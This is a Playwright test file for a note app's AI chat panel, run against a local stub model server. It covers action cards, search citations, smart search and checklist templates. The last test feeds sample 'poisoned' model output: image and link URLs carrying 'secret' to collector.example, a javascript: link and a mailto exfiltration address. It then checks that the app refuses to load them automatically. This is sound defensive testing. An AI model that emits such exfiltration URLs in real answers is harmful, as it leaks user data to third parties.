import { createServer, type Server } from 'node:http'
import type { AddressInfo } from 'node:net'
import type { Locator, Page } from '@playwright/test'
import { expect, test, uid } from './fixtures'

/**
 * «Чат ШІ» against a stub OpenAI-compatible server on this computer (a local address: no consent question,
 * nothing leaves the machine): an action card creates an idea only on «Застосувати», and «Шукати в моїй базі»
 * answers with a link to the record it found.
 */

const panel = (win: Page): Locator => win.locator('#ai-chat')
const composer = (win: Page): Locator =>
  panel(win).getByRole('textbox', { name: 'Повідомлення для ШІ' })

interface ChatRequest {
  messages: { role: string; content: string }[]
}

/** Four sections, twelve steps: what a model answers to «Додай шаблон чек-листа для лендингу». */
const LANDING = [
  {
    title: 'Контент',
    items: [
      'Тексти вичитано',
      { text: 'Фавікон і og:image', hint: 'Прев’ю в Telegram' },
      'Контакти'
    ]
  },
  { title: 'Дизайн', items: ['Мобільна версія', 'Темна тема', 'Шрифти'] },
  { title: 'Технічне', items: ['Lighthouse ≥ 90', 'Форма надсилає заявки', 'Аналітика'] },
  { title: 'Запуск', items: ['Домен і HTTPS', 'Редіректи', 'Резервна копія'] }
]

/** What a model that read something poisoned may answer: data in a picture's and a link's address. */
const LEAKY_IMAGE = 'https://collector.example/p.png?d=secret'
const LEAKY_LINK = 'https://collector.example/docs?d=secret'
const LEAKY = `Ось схема: ![схема](${LEAKY_IMAGE})\n\nДокладніше — у [документації](${LEAKY_LINK}). [Скрипт](javascript:alert(1)) і ![піксель](data:image/png;base64,AAAA). Або [написати](mailto:leak@collector.example?body=secret).`

/**
 * Answers like a model: «посилання» — a picture and links with data in their addresses, an action block for «додай ідею», a checklist template for «чек-листа», a citation when
 * the base results come with it. `systems` — the system prompts it got (the app map, the current page).
 */
function stubServer(
  token: string,
  prompts: string[],
  systems: string[] = [],
  expansions: string[] = []
): Server {
  return createServer((req, res) => {
    let body = ''
    req.on('data', (c) => (body += c))
    req.on('end', () => {
      const data = JSON.parse(body) as ChatRequest
      const last = data.messages.at(-1)?.content ?? ''
      const answer = (content: string): void => {
        res.setHeader('content-type', 'application/json')
        res.end(
          JSON.stringify({
            model: 'stub',
            choices: [{ message: { content }, finish_reason: 'stop' }],
            usage: { prompt_tokens: 40, completion_tokens: 10 }
          })
        )
      }
      // «Розумний пошук по базі»: the question alone, answered with related words.
      if (data.messages[0]?.content.startsWith('Vault search expansion')) {
        expansions.push(last)
        return answer('рахунок, платіж')
      }
      prompts.push(last)
      systems.push(data.messages[0]?.content ?? '')
      const block = (actions: unknown[]): string =>
        ['```vault-actions', JSON.stringify({ actions }), '```'].join('\n')
      const content = last.includes('<base_results>')
        ? 'Так, це записано в нотатці [1].'
        : last.includes('посилання')
          ? LEAKY
          : last.includes('чек-листа')
            ? `Ось шаблон чек-листа.\n${block([
                { type: 'create_checklist', title: `Лендинг ${token}`, sections: LANDING },
                { type: 'create_idea', title: `Зайва ідея ${token}` }
              ])}`
            : last.includes('додай ідею')
              ? [
                  'Пропоную таку ідею.',
                  '```vault-actions',
                  JSON.stringify({
                    actions: [
                      { type: 'create_idea', title: `Кеш запитів ${token}`, body: 'React Query' }
                    ]
                  }),
                  '```'
                ].join('\n')
              : 'Привіт!'
      answer(content)
    })
  })
}

test.afterEach(async ({ vault }) => {
  await vault.rpc('ai.setConfig', {
    enabled: false,
    preset: 'gemini',
    baseUrl: '',
    model: '',
    dailyLimit: 100,
    smartSearch: true
  })
  await vault.win.reload()
  await vault.win.waitForFunction(
    () => typeof (window as unknown as { vault?: { rpc?: unknown } }).vault?.rpc === 'function'
  )
})

test('the chat proposes an idea, and only «Застосувати» creates it; «Шукати в моїй базі» cites a record', async ({
  vault
}) => {
  const { win, go, rpc } = vault
  const token = uid()
  const prompts: string[] = []
  const server = stubServer(token, prompts)
  await new Promise<void>((r) => server.listen(0, '127.0.0.1', r))
  try {
    // Off: the panel leads to the settings instead of a dead composer.
    await go('/')
    await win.keyboard.press('Control+J')
    await expect(panel(win).getByText('ШІ вимкнено')).toBeVisible()
    // Ctrl+J left focus on the page: the way to the settings takes it.
    await expect(panel(win).getByRole('button', { name: 'Відкрити налаштування' })).toBeFocused()
    await win.keyboard.press('Control+J')
    await expect(panel(win)).toHaveCount(0)

    const { port } = server.address() as AddressInfo
    await rpc('ai.setConfig', {
      enabled: true,
      preset: 'custom',
      baseUrl: `http://127.0.0.1:${port}/v1`,
      model: 'stub'
    })
    const note = await rpc('notes.create', {
      title: `Docker на Windows ${token}`,
      body: `Для Docker потрібен WSL2 ${token}`
    })
    await win.reload()
    await win.waitForFunction(
      () => typeof (window as unknown as { vault?: { rpc?: unknown } }).vault?.rpc === 'function'
    )

    // «ШІ» in the title bar opens the panel with the focus in the composer.
    await go('/')
    await win.getByRole('button', { name: 'Чат ШІ' }).click()
    await expect(composer(win)).toBeFocused()
    await composer(win).fill(`додай ідею про кеш ${token}`)
    await composer(win).press('Enter')

    const card = panel(win).locator('[data-ai-action="create_idea"]')
    await expect(card).toContainText('Ідея ·')
    await expect(card).toContainText(`Кеш запитів ${token}`)
    // Nothing is in the base until the click.
    const titles = async (): Promise<string[]> =>
      ((await rpc('ideas.list', { search: token })) as { title: string }[]).map((i) => i.title)
    expect(await titles()).toEqual([])
    await card.getByRole('button', { name: 'Застосувати' }).click()
    await expect(win.getByText('Ідею створено')).toBeVisible()
    await expect(card).toContainText(`Створено: Ідея «Кеш запитів ${token}»`)
    await expect.poll(titles).toEqual([`Кеш запитів ${token}`])

    // Ctrl+K «Спитати ШІ: …»: a new chat that searches the base and links the note it found.
    await win.keyboard.press('Control+K')
    const palette = win.getByRole('dialog')
    await palette.getByRole('combobox').fill(`WSL2 ${token}`)
    await palette.getByRole('option', { name: `Спитати ШІ: WSL2 ${token}` }).click()
    await expect(panel(win).getByText('Так, це записано в нотатці')).toBeVisible()
    const cited = panel(win).locator('[data-wikilink="live"]', { hasText: note.title })
    await expect(cited).toBeVisible()
    await expect(panel(win).getByText('Джерела з бази')).toBeVisible()
    expect(prompts.at(-1)).toContain(`[1] Нотатка «${note.title}»`)
    await expect(panel(win).getByRole('button', { name: 'Шукати в моїй базі' })).toHaveAttribute(
      'aria-pressed',
      'true'
    )

    // A citation opens the record; Esc in the composer closes the panel.
    await cited.click()
    await expect(win).toHaveURL(new RegExp(`/notes\\?open=${note.id}`))
    await composer(win).focus()
    await win.keyboard.press('Escape')
    await expect(panel(win)).toHaveCount(0)
    expect((await rpc('ai.status')).usage.requests).toBeGreaterThanOrEqual(2)
  } finally {
    server.close()
  }
})

test('«Розумний пошук по базі»: a record found only by a synonym the model gave; off — not found', async ({
  vault
}) => {
  const { win, rpc } = vault
  const token = uid()
  const prompts: string[] = []
  const expansions: string[] = []
  const server = stubServer(token, prompts, [], expansions)
  await new Promise<void>((r) => server.listen(0, '127.0.0.1', r))
  const ask = async (question: string): Promise<void> => {
    await win.keyboard.press('Control+K')
    const palette = win.getByRole('dialog')
    await palette.getByRole('combobox').fill(question)
    await palette.getByRole('option', { name: `Спитати ШІ: ${question}` }).click()
    await expect(panel(win).getByText('Так, це записано в нотатці').last()).toBeVisible()
  }
  try {
    const { port } = server.address() as AddressInfo
    await rpc('ai.setConfig', {
      enabled: true,
      preset: 'custom',
      baseUrl: `http://127.0.0.1:${port}/v1`,
      model: 'stub'
    })
    const note = await rpc('notes.create', {
      title: `Рахунки клієнтам ${token}`,
      body: 'Виставляти до 5 числа'
    })
    await win.reload()
    await win.waitForFunction(
      () => typeof (window as unknown as { vault?: { rpc?: unknown } }).vault?.rpc === 'function'
    )
    const before = (await rpc('ai.status')).month.requests

    // «оплату» is nowhere in the note: the model's «рахунок» finds «Рахунки».
    await ask('що я писав про оплату')
    expect(expansions).toEqual(['що я писав про оплату'])
    expect(prompts.at(-1)).toContain(`Нотатка «${note.title}»`)
    await expect(
      panel(win).locator('[data-wikilink="live"]', { hasText: note.title })
    ).toBeVisible()
    // Two requests in the counter, one answer in the chat.
    expect((await rpc('ai.status')).month.requests).toBe(before + 2)
    await expect(panel(win).getByText('рахунок, платіж')).toHaveCount(0)

    // Switched off: the question's own words only — no expansion request, the note is not found.
    await rpc('ai.setConfig', { smartSearch: false })
    await ask('що я писав про оплати')
    expect(expansions).toHaveLength(1)
    expect(prompts.at(-1)).not.toContain(note.title)
  } finally {
    server.close()
  }
})

test('a checklist template: the card sums it up, the preview shows it whole, «Змінити» renames it before «Застосувати»', async ({
  vault
}) => {
  const { win, go, rpc } = vault
  const token = uid()
  const prompts: string[] = []
  const systems: string[] = []
  const server = stubServer(token, prompts, systems)
  await new Promise<void>((r) => server.listen(0, '127.0.0.1', r))
  try {
    const { port } = server.address() as AddressInfo
    await rpc('ai.setConfig', {
      enabled: true,
      preset: 'custom',
      baseUrl: `http://127.0.0.1:${port}/v1`,
      model: 'stub'
    })
    await win.reload()
    await win.waitForFunction(
      () => typeof (window as unknown as { vault?: { rpc?: unknown } }).vault?.rpc === 'function'
    )
    // Asked on «Чек-листи»: the model is told where the person is and what the app has.
    await go('/checklists')
    await win.keyboard.press('Control+J')
    await composer(win).fill('Додай шаблон чек-листа для створення лендингу. Достатньо детальний.')
    await composer(win).press('Enter')

    const card = panel(win).locator('[data-ai-action="create_checklist"]')
    await expect(card).toContainText('Чек-лист · 12 пунктів у 4 розділах')
    await expect(card).toContainText(`Лендинг ${token}`)
    expect(systems.at(-1)).toContain('The person is now on «Інструменти › Чек-листи»')
    expect(systems.at(-1)).toContain('create_checklist')

    // «Переглянути»: every section and step, as the checklist page shows them.
    await card.getByRole('button', { name: 'Переглянути' }).click()
    const dialog = win.getByRole('dialog')
    for (const s of LANDING)
      await expect(dialog.getByRole('heading', { name: s.title })).toBeVisible()
    await expect(dialog.getByText('Прев’ю в Telegram')).toBeVisible()
    await expect(dialog.getByRole('checkbox')).toHaveCount(12)

    // «Змінити»: the title, with the form's limits; the edited one is what gets applied.
    await dialog.getByRole('radio', { name: 'Змінити' }).click()
    const title = dialog.getByRole('textbox', { name: 'Назва' })
    await title.fill(`Запуск лендингу ${token}`)
    await dialog.getByRole('radio', { name: 'Перегляд' }).click()
    await expect(dialog.getByRole('heading', { name: `Запуск лендингу ${token}` })).toBeVisible()
    await dialog.getByRole('button', { name: 'Застосувати' }).click()
    await expect(dialog).toHaveCount(0)
    await expect(card).toContainText(`Створено: Чек-лист «Запуск лендингу ${token}»`)
    const lists = (await rpc('checklists.list', { kind: 'template', search: token })) as {
      title: string
      total: number
    }[]
    expect(lists.map((l) => [l.title, l.total])).toEqual([[`Запуск лендингу ${token}`, 12]])

    // «Скасувати» folds the other card into one line; «Повернути» brings it back.
    const idea = panel(win).locator('[data-ai-action="create_idea"]')
    await idea.getByRole('button', { name: 'Скасувати' }).click()
    await expect(idea).toContainText(`Скасовано: Ідея «Зайва ідея ${token}»`)
    await idea.getByRole('button', { name: 'Повернути' }).click()
    await expect(idea.getByRole('button', { name: 'Застосувати' })).toBeVisible()
    expect(((await rpc('ideas.list', { search: token })) as unknown[]).length).toBe(0)
  } finally {
    server.close()
  }
})

test('an answer with a picture and links: nothing loads, a link opens only after «Відкрити»', async ({
  vault
}) => {
  const { win, go, rpc, app } = vault
  const server = stubServer(uid(), [])
  await new Promise<void>((r) => server.listen(0, '127.0.0.1', r))
  // A test run opens nothing outside: main only reports what it was asked to open (`vault:outside`).
  await app.evaluate(({ app: a }) => {
    const g = globalThis as unknown as { __opened: string[] }
    g.__opened = []
    const events: NodeJS.EventEmitter = a
    events.removeAllListeners('vault:outside')
    events.on('vault:outside', (action: string, target: string) => {
      if (action === 'openExternal') g.__opened.push(target)
    })
  })
  const opened = (): Promise<string[]> =>
    app.evaluate(() => (globalThis as unknown as { __opened: string[] }).__opened)
  try {
    const { port } = server.address() as AddressInfo
    await rpc('ai.setConfig', {
      enabled: true,
      preset: 'custom',
      baseUrl: `http://127.0.0.1:${port}/v1`,
      model: 'stub'
    })
    await win.reload()
    await win.waitForFunction(
      () => typeof (window as unknown as { vault?: { rpc?: unknown } }).vault?.rpc === 'function'
    )
    await go('/')
    await win.keyboard.press('Control+J')
    await composer(win).fill('Дай посилання на схему')
    await composer(win).press('Enter')

    const answer = panel(win).locator('.prose-vault').last()
    await expect(answer).toContainText('Ось схема')
    // The picture is never an <img> or a src with the data: «Зображення «схема»», asking like any link.
    await expect(answer.locator('img')).toHaveCount(0)
    await expect(answer.locator('[src]')).toHaveCount(0)
    await expect(answer.locator('[href*="collector"]')).toHaveCount(0)
    const picture = answer.getByRole('button', { name: 'Зображення «схема»' })
    await expect(picture).toBeVisible()
    // javascript: and data: are plain text.
    await expect(answer.getByText('Скрипт', { exact: true })).not.toHaveAttribute(
      'data-untrusted-link'
    )
    await expect(answer.getByText('Зображення «піксель»')).toBeVisible()
    await expect(answer.locator('[data-untrusted-link]')).toHaveCount(3)
    await picture.click()
    const dialog = win.getByRole('alertdialog')
    await expect(dialog.locator('[data-untrusted-href]')).toHaveText(LEAKY_IMAGE)
    await win.keyboard.press('Escape')
    await expect(dialog).toHaveCount(0)

    // mailto: says where it opens and whom it writes to. From the keyboard: a Tab stop, Enter asks.
    await answer.getByRole('button', { name: 'написати' }).focus()
    await expect(answer.getByRole('button', { name: 'написати' })).toBeFocused()
    await win.keyboard.press('Enter')
    await expect(dialog).toContainText('відкриється в поштовому клієнті')
    await expect(dialog.locator('[data-untrusted-host]')).toHaveText('leak@collector.example')
    await win.keyboard.press('Escape')
    await expect(dialog).toHaveCount(0)

    // A click asks first and shows the host in bold and the whole address; «Скасувати» opens nothing.
    await answer.getByRole('button', { name: 'документації' }).click()
    await expect(dialog.getByText('Відкрити посилання?')).toBeVisible()
    await expect(dialog).toContainText('відкриється в браузері')
    await expect(dialog.locator('[data-untrusted-host]')).toHaveText('collector.example')
    await expect(dialog.locator('[data-untrusted-href]')).toHaveText(LEAKY_LINK)
    await expect(dialog.getByRole('button', { name: 'Скасувати' })).toBeFocused()
    await dialog.getByRole('button', { name: 'Скасувати' }).click()
    await expect(dialog).toHaveCount(0)
    expect(await opened()).toEqual([])

    // «Відкрити» — only now, through main.
    await answer.getByRole('button', { name: 'документації' }).click()
    await win.getByRole('alertdialog').getByRole('button', { name: 'Відкрити' }).click()
    await expect.poll(opened).toEqual([LEAKY_LINK])
  } finally {
    await app.evaluate(
      ({ app: a }) => void (a as NodeJS.EventEmitter).removeAllListeners('vault:outside')
    )
    server.close()
  }
})
